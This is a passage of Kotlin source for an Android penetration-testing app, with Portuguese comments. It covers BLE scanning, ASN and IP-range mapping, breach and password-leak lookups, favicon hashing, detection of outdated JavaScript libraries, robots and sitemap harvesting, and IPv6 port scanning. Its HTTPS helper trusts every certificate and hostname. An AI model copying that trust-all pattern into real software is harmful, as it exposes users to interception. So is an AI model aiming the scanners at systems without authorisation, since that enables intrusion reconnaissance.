        val durationMs = p.optInt("seconds", 8).coerceIn(3, 20) * 1000L

        val permOk = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            ContextCompat.checkSelfPermission(ctx, Manifest.permission.BLUETOOTH_SCAN) == PackageManager.PERMISSION_GRANTED
        } else {
            ContextCompat.checkSelfPermission(ctx, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
        }
        if (!permOk) throw IllegalStateException("Permissao de Bluetooth/localizacao negada. Conceda nas configuracoes do app.")

        val btManager = ctx.getSystemService(Context.BLUETOOTH_SERVICE) as? android.bluetooth.BluetoothManager
            ?: throw IllegalStateException("Bluetooth indisponivel neste dispositivo.")
        val adapter = btManager.adapter ?: throw IllegalStateException("Este dispositivo nao possui Bluetooth.")
        if (!adapter.isEnabled) throw IllegalStateException("Bluetooth desligado. Ative o Bluetooth e tente de novo.")
        val scanner = adapter.bluetoothLeScanner ?: throw IllegalStateException("BLE scanner indisponivel agora (tente de novo).")

        val found = java.util.concurrent.ConcurrentHashMap<String, JSONObject>()
        val latch = java.util.concurrent.CountDownLatch(1)
        val callback = object : android.bluetooth.le.ScanCallback() {
            override fun onScanResult(callbackType: Int, result: android.bluetooth.le.ScanResult) {
                try {
                    val addr = result.device?.address ?: return
                    val name = try { result.device?.name } catch (_: SecurityException) { null }
                        ?: result.scanRecord?.deviceName ?: "<desconhecido>"
                    found[addr] = JSONObject().apply {
                        put("address", addr); put("name", name); put("rssi", result.rssi)
                        put("connectable", if (Build.VERSION.SDK_INT >= 26) result.isConnectable else true)
                    }
                } catch (_: Exception) {
                }
            }
            override fun onScanFailed(errorCode: Int) {
                latch.countDown()
            }
        }
        try {
            scanner.startScan(callback)
        } catch (e: SecurityException) {
            throw IllegalStateException("Sem permissao para iniciar scan BLE: ${e.message}")
        }
        latch.await(durationMs, java.util.concurrent.TimeUnit.MILLISECONDS)
        try { scanner.stopScan(callback) } catch (_: Exception) {
        }

        val arr = JSONArray()
        found.values.sortedByDescending { it.getInt("rssi") }.forEach { arr.put(it) }
        return JSONObject().apply { put("count", arr.length()); put("devices", arr) }
    }

    // ---------------------------------------------------------- Traffic Monitor
    private fun vpnLog(): JSONObject {
        return JSONObject().apply {
            put("running", DnsMonitorVpnService.isRunning)
            put("log", DnsMonitorVpnService.snapshot())
        }
    }

    // -------------------------------------------------------- RDAP / ASN (BGPView)
    // Dado um IP, dominio ou ASN (ex.: AS13335), devolve o dono oficial do bloco
    // de IP e, no caso de ASN, TODOS os blocos (CIDR) que esse provedor possui -
    // util pra mapear a infraestrutura completa de uma hospedagem/empresa.
    private fun rdap(p: JSONObject): JSONObject {
        val raw = cleanHost(p.optString("query"))
        if (raw.isEmpty()) throw IllegalArgumentException("Informe um IP, dominio ou ASN (ex.: AS13335).")
        val asnNum = when {
            Regex("(?i)^AS\\d+$").matches(raw) -> raw.drop(2).toIntOrNull()
            Regex("^\\d+$").matches(raw) -> raw.toIntOrNull()
            else -> null
        }
        val result = JSONObject().apply { put("query", raw) }
        val prefixes = JSONArray()

        if (asnNum != null) {
            val (c1, b1) = httpGet("https://api.bgpview.io/asn/$asnNum", 12000)
            val j1 = try { JSONObject(b1).optJSONObject("data") } catch (_: Exception) { null }
            if (c1 != 200 || j1 == null) throw IllegalStateException("ASN AS$asnNum nao encontrado.")
            result.put("asn", asnNum)
            result.put("name", j1.optString("name"))
            result.put("description", j1.optString("description_short"))
            result.put("country", j1.optString("country_code"))
            j1.optJSONObject("rir_allocation")?.let { rir ->
                result.put("rir", rir.optString("rir_name"))
                result.put("allocated", rir.optString("date_allocated"))
            }
            try {
                val (_, b2) = httpGet("https://api.bgpview.io/asn/$asnNum/prefixes", 15000)
                val j2 = JSONObject(b2).optJSONObject("data")
                for (key in listOf("ipv4_prefixes", "ipv6_prefixes")) {
                    j2?.optJSONArray(key)?.let { arr ->
                        for (i in 0 until arr.length()) {
                            val pre = arr.getJSONObject(i)
                            prefixes.put(JSONObject().apply {
                                put("prefix", pre.optString("prefix"))
                                put("name", pre.optString("name"))
                                put("country", pre.optString("country_code"))
                            })
                        }
                    }
                }
            } catch (_: Exception) {
            }
        } else {
            val ip = try { InetAddress.getByName(raw).hostAddress ?: raw } catch (_: Exception) { raw }
            result.put("ip", ip)
            val (c, b) = httpGet("https://api.bgpview.io/ip/$ip", 12000)
            val j = try { JSONObject(b).optJSONObject("data") } catch (_: Exception) { null }
            if (c != 200 || j == null) throw IllegalStateException("Sem dados RDAP/BGP para $ip.")
            j.optJSONObject("rir_allocation")?.let { rir ->
                result.put("rir", rir.optString("rir_name"))
                result.put("allocated", rir.optString("date_allocated"))
            }
            var bestAsn: JSONObject? = null
            j.optJSONArray("prefixes")?.let { arr ->
                for (i in 0 until arr.length()) {
                    val pre = arr.getJSONObject(i)
                    val asnObj = pre.optJSONObject("asn")
                    prefixes.put(JSONObject().apply {
                        put("prefix", pre.optString("prefix"))
                        put("name", pre.optString("name"))
                        put("description", pre.optString("description"))
                        put("country", pre.optString("country_code"))
                        put("asn", asnObj?.optInt("asn") ?: 0)
                        put("asn_name", asnObj?.optString("name") ?: "")
                    })
                    if (bestAsn == null) bestAsn = asnObj
                }
            }
            bestAsn?.let {
                result.put("asn", it.optInt("asn"))
                result.put("name", it.optString("name"))
                result.put("description", it.optString("description"))
                result.put("country", it.optString("country_code"))
            }
        }
        result.put("prefixes", prefixes)
        return result
    }

    // --------------------------------------------------- Vazamentos (HaveIBeenPwned)
    // Exige chave de API gratuita do proprio usuario (haveibeenpwned.com/API/Key);
    // a chave so e usada no header da requisicao a HIBP, nunca armazenada por nos.
    private fun breach(p: JSONObject): JSONObject {
        val email = p.optString("email").trim()
        if (email.isEmpty()) throw IllegalArgumentException("Informe um e-mail.")
        val apiKey = p.optString("apiKey").trim()
        if (apiKey.isEmpty()) {
            throw IllegalArgumentException(
                "Essa consulta exige uma chave de API gratuita da HaveIBeenPwned " +
                    "(haveibeenpwned.com/API/Key). Cole-a no campo de chave."
            )
        }
        val enc = java.net.URLEncoder.encode(email, "UTF-8")
        val conn = openConn("https://haveibeenpwned.com/api/v3/breachedaccount/$enc?truncateResponse=false")
        conn.requestMethod = "GET"
        conn.connectTimeout = 12000
        conn.readTimeout = 12000
        conn.setRequestProperty("hibp-api-key", apiKey)
        conn.setRequestProperty("User-Agent", "PenToolkit/1.0")
        val code = conn.responseCode
        val body = try {
            (if (code in 200..299) conn.inputStream else conn.errorStream)?.readBytes()?.toString(Charsets.UTF_8) ?: ""
        } catch (_: Exception) {
            ""
        }
        conn.disconnect()
        return when (code) {
            200 -> {
                val arr = JSONArray(body)
                val breaches = JSONArray()
                for (i in 0 until arr.length()) {
                    val b = arr.getJSONObject(i)
                    breaches.put(JSONObject().apply {
                        put("name", b.optString("Name"))
                        put("date", b.optString("BreachDate"))
                        put("count", b.optLong("PwnCount"))
                        put("classes", b.optJSONArray("DataClasses") ?: JSONArray())
                        put("description", b.optString("Description").replace(Regex("<[^>]+>"), ""))
                    })
                }
                JSONObject().apply { put("email", email); put("found", true); put("breaches", breaches) }
            }
            404 -> JSONObject().apply { put("email", email); put("found", false); put("breaches", JSONArray()) }
            401 -> throw IllegalStateException("Chave de API da HIBP invalida.")
            429 -> throw IllegalStateException("Limite de taxa da HIBP excedido, tente de novo em alguns segundos.")
            else -> throw IllegalStateException("HIBP retornou HTTP $code.")
        }
    }

    // -------------------------------------------- Senha vazada (k-anonymity, sem chave)
    // So o prefixo de 5 chars do SHA1 da senha sai do aparelho (modelo k-anonymity
    // da propria HIBP) - a senha completa e o hash completo nunca sao enviados.
    private fun pwpwned(p: JSONObject): JSONObject {
        val pass = p.optString("password")
        if (pass.isEmpty()) throw IllegalArgumentException("Informe uma senha para verificar.")
        val sha1 = MessageDigest.getInstance("SHA-1").digest(pass.toByteArray(Charsets.UTF_8))
            .joinToString("") { "%02X".format(it) }
        val prefix = sha1.substring(0, 5)
        val suffix = sha1.substring(5)
        val (code, body) = httpGet("https://api.pwnedpasswords.com/range/$prefix", 10000)
        if (code != 200) throw IllegalStateException("Falha ao consultar Pwned Passwords (HTTP $code).")
        var count = 0
        for (line in body.lines()) {
            val parts = line.trim().split(":")
            if (parts.size == 2 && parts[0].equals(suffix, ignoreCase = true)) {
                count = parts[1].toIntOrNull() ?: 0
                break
            }
        }
        return JSONObject().apply { put("breached", count > 0); put("count", count) }
    }

    // ---------------------------------------------------------------- Favicon Hash
    // Replica o algoritmo do Shodan (http.favicon.hash): MurmurHash3 x86_32 sobre
    // o favicon re-codificado em base64 no formato do Python (76 chars/linha).
    private fun favicon(p: JSONObject): JSONObject {
        var url = p.optString("url").trim()
        if (url.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!url.startsWith("http://") && !url.startsWith("https://")) url = "https://$url"
        val base = URL(url)
        val port = if (base.port != -1 && base.port != base.defaultPort) ":${base.port}" else ""
        val favUrl = "${base.protocol}://${base.host}$port/favicon.ico"
        val conn = openConn(favUrl)
        conn.requestMethod = "GET"
        conn.connectTimeout = 10000
        conn.readTimeout = 10000
        conn.setRequestProperty("User-Agent", "PenToolkit/1.0")
        val code = conn.responseCode
        if (code !in 200..299) {
            conn.disconnect()
            throw IllegalStateException("favicon.ico nao encontrado (HTTP $code).")
        }
        val bytes = conn.inputStream.readBytes()
        conn.disconnect()
        if (bytes.isEmpty()) throw IllegalStateException("favicon.ico vazio.")
        val hash = murmur3_32(pythonBase64Encode(bytes).toByteArray(Charsets.US_ASCII))
        return JSONObject().apply { put("url", favUrl); put("size", bytes.size); put("mmh3", hash) }
    }

    private fun pythonBase64Encode(data: ByteArray): String {
        val b64 = java.util.Base64.getEncoder().encodeToString(data)
        val sb = StringBuilder()
        var i = 0
        while (i < b64.length) {
            val end = minOf(i + 76, b64.length)
            sb.append(b64, i, end)
            sb.append('\n')
            i = end
        }
        return sb.toString()
    }

    private fun murmur3_32(data: ByteArray, seed: Int = 0): Int {
        val c1 = 0xcc9e2d51.toInt()
        val c2 = 0x1b873593.toInt()
        var h = seed
        var i = 0
        val nblocks = data.size / 4
        repeat(nblocks) {
            var k = (data[i].toInt() and 0xff) or
                ((data[i + 1].toInt() and 0xff) shl 8) or
                ((data[i + 2].toInt() and 0xff) shl 16) or
                ((data[i + 3].toInt() and 0xff) shl 24)
            i += 4
            k *= c1
            k = (k shl 15) or (k ushr 17)
            k *= c2
            h = h xor k
            h = (h shl 13) or (h ushr 19)
            h = h * 5 + 0xe6546b64.toInt()
        }
        var k1 = 0
        val tail = data.size and 3
        if (tail == 3) k1 = k1 xor ((data[i + 2].toInt() and 0xff) shl 16)
        if (tail >= 2) k1 = k1 xor ((data[i + 1].toInt() and 0xff) shl 8)
        if (tail >= 1) {
            k1 = k1 xor (data[i].toInt() and 0xff)
            k1 *= c1
            k1 = (k1 shl 15) or (k1 ushr 17)
            k1 *= c2
            h = h xor k1
        }
        h = h xor data.size
        h = h xor (h ushr 16)
        h *= 0x85ebca6b.toInt()
        h = h xor (h ushr 13)
        h *= 0xc2b2ae35.toInt()
        h = h xor (h ushr 16)
        return h
    }

    // --------------------------------------------------- Bibliotecas JS vulneraveis
    // Heuristica estilo Retire.js: detecta nome+versao de libs JS comuns (pelo nome
    // do arquivo ou banner no topo do corpo) e compara com um historico pequeno de
    // CVEs conhecidas. Deteccao best-effort, igual a qualquer scanner desse tipo.
    private val jsLibPatterns = linkedMapOf(
        "jquery" to Regex("""(?i)jquery[.\-]?v?(\d+\.\d+\.\d+)"""),
        "bootstrap" to Regex("""(?i)bootstrap[^\n]{0,30}?v?(\d+\.\d+\.\d+)"""),
        "angular" to Regex("""(?i)angularjs\s+v?(\d+\.\d+\.\d+)"""),
        "lodash" to Regex("""(?i)lodash[^\n]{0,20}?v?(\d+\.\d+\.\d+)"""),
        "moment" to Regex("""(?i)moment\.js[^\n]{0,20}?version\s+(\d+\.\d+\.\d+)"""),
        "handlebars" to Regex("""(?i)handlebars[^\n]{0,20}?v?(\d+\.\d+\.\d+)""")
    )
    private val jsVulnDb = listOf(
        Triple("jquery", "3.5.0", "XSS via jQuery.html()/.append() em versoes < 3.5.0 (CVE-2020-11022/11023)."),
        Triple("bootstrap", "4.3.1", "XSS em tooltip/popover/affix/collapse em versoes antigas (CVE-2018-14040/41/42)."),
        Triple("angular", "1.6.3", "Sandbox bypass / XSS em AngularJS anterior a 1.6.3."),
        Triple("lodash", "4.17.12", "Prototype pollution em lodash anterior a 4.17.12 (CVE-2019-10744)."),
        Triple("moment", "2.29.4", "ReDoS em moment.js anterior a 2.29.4 (CVE-2022-31129)."),
        Triple("handlebars", "4.7.7", "RCE / prototype pollution em Handlebars anterior a 4.7.7 (CVE-2021-23369/23383).")
    )
    private fun versionLt(a: String, b: String): Boolean {
        val pa = a.split(".").map { it.toIntOrNull() ?: 0 }
        val pb = b.split(".").map { it.toIntOrNull() ?: 0 }
        for (i in 0 until maxOf(pa.size, pb.size)) {
            val x = pa.getOrElse(i) { 0 }
            val y = pb.getOrElse(i) { 0 }
            if (x != y) return x < y
        }
        return false
    }

    private fun libscan(p: JSONObject): JSONObject {
        var url = p.optString("url").trim()
        if (url.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!url.startsWith("http://") && !url.startsWith("https://")) url = "https://$url"
        val (_, html) = httpGet(url, 15000, "Mozilla/5.0 (PenToolkit)")
        val base = URL(url)
        val jsFiles = sortedSetOf<String>()
        Regex("""(?i)<script[^>]+src\s*=\s*["']([^"']+)""").findAll(html).forEach {
            absolutize(base, it.groupValues[1])?.let { u -> jsFiles.add(u) }
        }
        val found = JSONArray()
        val checked = mutableSetOf<String>()
        for (jsUrl in jsFiles.take(15)) {
            for ((lib, re) in jsLibPatterns) {
                if (lib in checked) continue
                var version = re.find(jsUrl)?.groupValues?.get(1)
                if (version == null) {
                    try {
                        val (_, body) = httpGet(jsUrl, 8000)
                        version = re.find(body.take(600))?.groupValues?.get(1)
                    } catch (_: Exception) {
                    }
                }
                if (version != null) {
                    checked.add(lib)
                    val vulnEntry = jsVulnDb.find { it.first == lib }
                    val vulnerable = vulnEntry != null && versionLt(version, vulnEntry.second)
                    found.put(JSONObject().apply {
                        put("lib", lib); put("version", version); put("file", jsUrl)
                        put("vulnerable", vulnerable)
                        put("note", if (vulnerable) vulnEntry!!.third else "Sem vulnerabilidade conhecida nesta lista para essa versao.")
                    })
                }
            }
        }
        return JSONObject().apply { put("url", url); put("libs", found) }
    }

    // ------------------------------------------ security.txt / robots.txt / sitemap
    private fun wellknown(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("domain"))
        val origin = "https://$domain"
        val result = JSONObject().apply { put("domain", domain) }

        var secBody = ""
        try {
            val (c1, b1) = httpGet("$origin/.well-known/security.txt", 10000)
            secBody = if (c1 == 200) b1 else ""
            if (secBody.isBlank()) {
                val (c2, b2) = httpGet("$origin/security.txt", 10000)
                if (c2 == 200) secBody = b2
            }
        } catch (_: Exception) {
        }
        val secFields = JSONObject()
        if (secBody.isNotBlank()) {
            Regex("""(?im)^(Contact|Expires|Encryption|Policy|Acknowledgments|Preferred-Languages|Canonical|Hiring):\s*(.+)$""")
                .findAll(secBody).forEach { m -> secFields.put(m.groupValues[1], m.groupValues[2].trim()) }
        }
        result.put("security_txt", secFields)

        val disallow = JSONArray()
        val sitemaps = sortedSetOf<String>()
        try {
            val (c, b) = httpGet("$origin/robots.txt", 10000)
            if (c == 200) {
                b.lines().forEach { line ->
                    val l = line.trim()
                    if (l.startsWith("Disallow:", true)) disallow.put(l.substringAfter(":").trim())
                    if (l.startsWith("Sitemap:", true)) sitemaps.add(l.substringAfter(":").trim())
                }
            }
        } catch (_: Exception) {
        }
        result.put("robots_disallow", disallow)

        if (sitemaps.isEmpty()) sitemaps.add("$origin/sitemap.xml")
        val urls = JSONArray()
        for (sm in sitemaps.take(3)) {
            try {
                val (c, b) = httpGet(sm, 12000)
                if (c == 200) Regex("""(?i)<loc>\s*([^<\s]+)\s*</loc>""").findAll(b).forEach { urls.put(it.groupValues[1]) }
            } catch (_: Exception) {
            }
            if (urls.length() > 300) break
        }
        result.put("sitemap_urls", urls)
        return result
    }

    // --------------------------------------------------------------------- IPv6 Scan
    private fun ipv6scan(p: JSONObject): JSONObject {
        val host = cleanHost(p.optString("host"))
        if (host.isEmpty()) throw IllegalArgumentException("Host nao informado.")
        val addrs = try {
            InetAddress.getAllByName(host)
        } catch (e: UnknownHostException) {
            throw IllegalArgumentException("Nao foi possivel resolver '$host'.")
        }
        val v6 = addrs.filterIsInstance<java.net.Inet6Address>().mapNotNull { it.hostAddress }.filter { it.isNotEmpty() }
        if (v6.isEmpty()) {
            return JSONObject().apply { put("host", host); put("ipv6_addresses", JSONArray()); put("open_ports", JSONArray()) }
        }
        val target = v6.first()
        val ports = parsePorts(p.optString("ports")) ?: commonPorts.keys.sorted()
        val open = JSONArray()
        ports.map { port -> pool.submit<JSONObject?> { scanPort(target, port) } }
            .mapNotNull { it.get() }.sortedBy { it.getInt("port") }.forEach { open.put(it) }
        return JSONObject().apply {
            put("host", host)
            put("ipv6_addresses", JSONArray().also { a -> v6.forEach { a.put(it) } })
            put("ip", target)
            put("open_ports", open)
        }
    }

    // -------------------------------------------------------------------- Helpers
    private fun httpGet(urlStr: String, timeout: Int, ua: String = "PenToolkit/1.0"): Pair<Int, String> {
        val conn = openConn(urlStr)
        conn.requestMethod = "GET"
        conn.instanceFollowRedirects = true
        conn.connectTimeout = timeout
        conn.readTimeout = timeout
        conn.setRequestProperty("User-Agent", ua)
        conn.setRequestProperty("Accept", "*/*")
        val code = conn.responseCode
        val stream = if (code in 200..399) conn.inputStream else (conn.errorStream ?: conn.inputStream)
        val body = try { stream.readBytes().toString(Charsets.UTF_8) } catch (_: Exception) { "" }
        conn.disconnect()
        return Pair(code, body)
    }

    private fun absolutize(base: URL, href: String): String? = try {
        if (href.isBlank() || href.startsWith("javascript:") ||
            href.startsWith("mailto:") || href.startsWith("data:") || href.startsWith("tel:")
        ) null else URL(base, href).toString()
    } catch (_: Exception) {
        null
    }

    private fun localIPv4(): String? {
        try {
            val ifaces = java.net.NetworkInterface.getNetworkInterfaces()
            for (iface in ifaces) {
                if (!iface.isUp || iface.isLoopback) continue
                for (addr in iface.inetAddresses) {
                    if (!addr.isLoopbackAddress && addr is java.net.Inet4Address) {
                        val ip = addr.hostAddress ?: continue
                        if (ip.startsWith("192.168.") || ip.startsWith("10.") || ip.startsWith("172.")) return ip
                    }
                }
            }
        } catch (_: Exception) {
        }
        return null
    }

    private fun openConn(url: String): HttpURLConnection {
        val conn = URL(url).openConnection() as HttpURLConnection
        if (conn is HttpsURLConnection) {
            // Aceita certificados autoassinados (comum em alvos internos de teste).
            try {
                val ctx = SSLContext.getInstance("TLS")
                ctx.init(null, arrayOf(TrustAllManager()), java.security.SecureRandom())
                conn.sslSocketFactory = ctx.socketFactory
                conn.hostnameVerifier = javax.net.ssl.HostnameVerifier { _, _ -> true }
            } catch (_: Exception) {
            }
        }
        return conn
    }

    private fun headerIgnoreCase(map: Map<String?, List<String>>, name: String): String? {
        for ((k, v) in map) {
            if (k != null && k.equals(name, ignoreCase = true)) return v.joinToString(", ")
        }
        return null
    }

    private fun parsePorts(spec: String?): List<Int>? {
        if (spec.isNullOrBlank()) return null
        val ports = sortedSetOf<Int>()
        for (part in spec.split(",")) {
            val t = part.trim()
            when {
                "-" in t -> {
                    val (a, b) = t.split("-", limit = 2)
                    val lo = a.trim().toIntOrNull() ?: continue
                    val hi = b.trim().toIntOrNull() ?: continue
                    for (x in lo..hi) if (x in 1..65535) ports.add(x)
                }
                t.toIntOrNull() != null -> t.toInt().let { if (it in 1..65535) ports.add(it) }
            }
        }
        return if (ports.isEmpty()) null else ports.toList()
    }

    private fun cleanHost(raw: String): String =
        raw.trim().removePrefix("https://").removePrefix("http://").trimEnd('/').substringBefore('/')

    private fun cleanDomain(raw: String): String {
        val d = cleanHost(raw).lowercase()
        if (d.isEmpty()) throw IllegalArgumentException("Dominio nao informado.")
        return d
    }

    private class TrustAllManager : X509TrustManager {
        override fun checkClientTrusted(chain: Array<out java.security.cert.X509Certificate>?, authType: String?) {}
        override fun checkServerTrusted(chain: Array<out java.security.cert.X509Certificate>?, authType: String?) {}
        override fun getAcceptedIssuers(): Array<java.security.cert.X509Certificate> = arrayOf()
    }

    companion object {
        // Limite de tamanho p/ strings/binwalk/carving (arquivo inteiro vira ByteArray em memoria).
        private const val MAX_FILE_BYTES = 20_000_000
    }
}
